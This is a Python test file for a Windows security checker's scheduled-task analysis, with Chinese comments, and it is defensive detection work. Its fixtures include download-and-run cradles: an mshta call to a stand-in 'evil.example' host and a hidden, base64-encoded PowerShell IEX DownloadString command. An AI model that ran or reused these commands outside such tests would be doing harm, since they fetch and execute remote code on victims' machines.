# Copyright 2026 H2C工作室 甘霖老師
# Licensed under the Apache License, Version 2.0 — see LICENSE.
"""Windows 排程工作：JSON 解析、Microsoft 內建排程降噪、風險規則（不 shell out）。"""
from __future__ import annotations

import base64
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1]))
import H2C_PcSecCheck as m  # noqa: E402


def _task(path, name, execute="", args="", typ="Exec", user="SYSTEM", hidden=False):
    return {
        "Path": path, "Name": name, "State": "Ready", "Author": "x", "User": user,
        "RunLevel": "Highest", "Hidden": hidden, "Triggers": ["Logon"],
        "Actions": {"Type": typ, "Execute": execute, "Arguments": args},  # 單一 action 時 PS 不包陣列
    }


def _rows(*tasks, tree=False, nosd=None):
    return m._parse_scheduled_tasks({"Tasks": list(tasks), "TreeReadable": tree, "NoSD": nosd or []})


def _sev(rows):
    return sorted(f["severity"] for f in m._analyze_scheduled_tasks(rows))


def test_microsoft_builtin_tasks_are_skipped():
    rows, skipped = _rows(
        _task("\\Microsoft\\Windows\\Defrag\\", "ScheduledDefrag", r"%windir%\system32\defrag.exe", "-c"),
        _task("\\Microsoft\\Windows\\X\\", "Com", "{1234}", typ="ComHandler"),
        _task("\\Microsoft\\Windows\\Y\\", "Bare", "rundll32.exe", "foo.dll,Bar"),
    )
    assert rows == [] and skipped == 3


def test_microsoft_path_outside_system_dirs_is_kept_and_flagged():
    rows, skipped = _rows(
        _task("\\Microsoft\\Windows\\Update\\", "Fake", r"C:\Users\Public\svc.exe"),
    )
    assert skipped == 0 and len(rows) == 1
    assert rows[0]["名稱"] == "\\Microsoft\\Windows\\Update\\Fake"
    assert _sev(rows) == [3]  # Users\Public 為可疑路徑


def test_microsoft_path_with_download_cradle_is_kept():
    rows, _ = _rows(_task("\\Microsoft\\Windows\\Z\\", "Upd",
                          r"C:\Windows\System32\mshta.exe", "http://evil.example/a.hta"))
    assert len(rows) == 1
    assert _sev(rows) == [3]
    assert "系統工具下載" in m._analyze_scheduled_tasks(rows)[0]["title"]


def test_third_party_task_normal_has_no_finding():
    rows, _ = _rows(_task("\\", "Adobe Acrobat Update Task",
                          r"C:\Program Files (x86)\Common Files\Adobe\ARM\1.0\AdobeARM.exe"))
    assert len(rows) == 1 and rows[0]["來源"] == "工作排程器"
    assert _sev(rows) == []


def test_encoded_powershell_task_is_critical():
    enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://x')".encode("utf-16-le")).decode()
    rows, _ = _rows(_task("\\", "Updater", "powershell.exe", f"-nop -w hidden -enc {enc}"))
    findings = m._analyze_scheduled_tasks(rows)
    assert [f["severity"] for f in findings] == [4]  # 不與 LOLBin 規則重複計
    assert findings[0]["category"] == "suspicious_startup"


def test_hidden_third_party_task_is_info_only():
    rows, _ = _rows(_task("\\", "Agent", r"C:\Program Files\Vendor\agent.exe", hidden=True))
    assert _sev(rows) == [0]


def test_sd_removed_hidden_task_is_critical_only_when_tree_readable():
    rows, _ = _rows(tree=True, nosd=["\\Microsoft\\Windows\\Evil"])
    assert rows[0]["狀態"] == "無 SD（隱藏排程）"
    assert _sev(rows) == [4]
    rows, _ = _rows(tree=False, nosd=["\\Microsoft\\Windows\\Evil"])
    assert rows == []


def test_multiple_actions_joined_and_bad_input_tolerated():
    t = _task("\\", "Multi")
    t["Actions"] = [
        {"Type": "Exec", "Execute": r"C:\Program Files\A\a.exe", "Arguments": "/x"},
        {"Type": "ComHandler", "Execute": "{ABCD}", "Arguments": ""},
    ]
    rows, _ = _rows(t, "garbage")
    assert rows[0]["命令/路徑"] == r"C:\Program Files\A\a.exe /x && [COM] {ABCD}"
    assert m._parse_scheduled_tasks(None) == ([], 0)


def test_report_outputs_include_scheduled_task_section():
    rows, _ = _rows(_task("\\", "T", r"C:\Program Files\A\a.exe"))
    report = {"排程工作": rows}
    html = m.generate_html("PC", "192.0.2.1", report, [], 0, "info")
    assert "排程工作" in html and "a.exe" in html
    wb = m.generate_xlsx(report, [])
    ws = wb["排程工作"]
    assert ws.cell(1, 4).value == "執行身分"
    assert ws.cell(2, 2).value == "\\T"
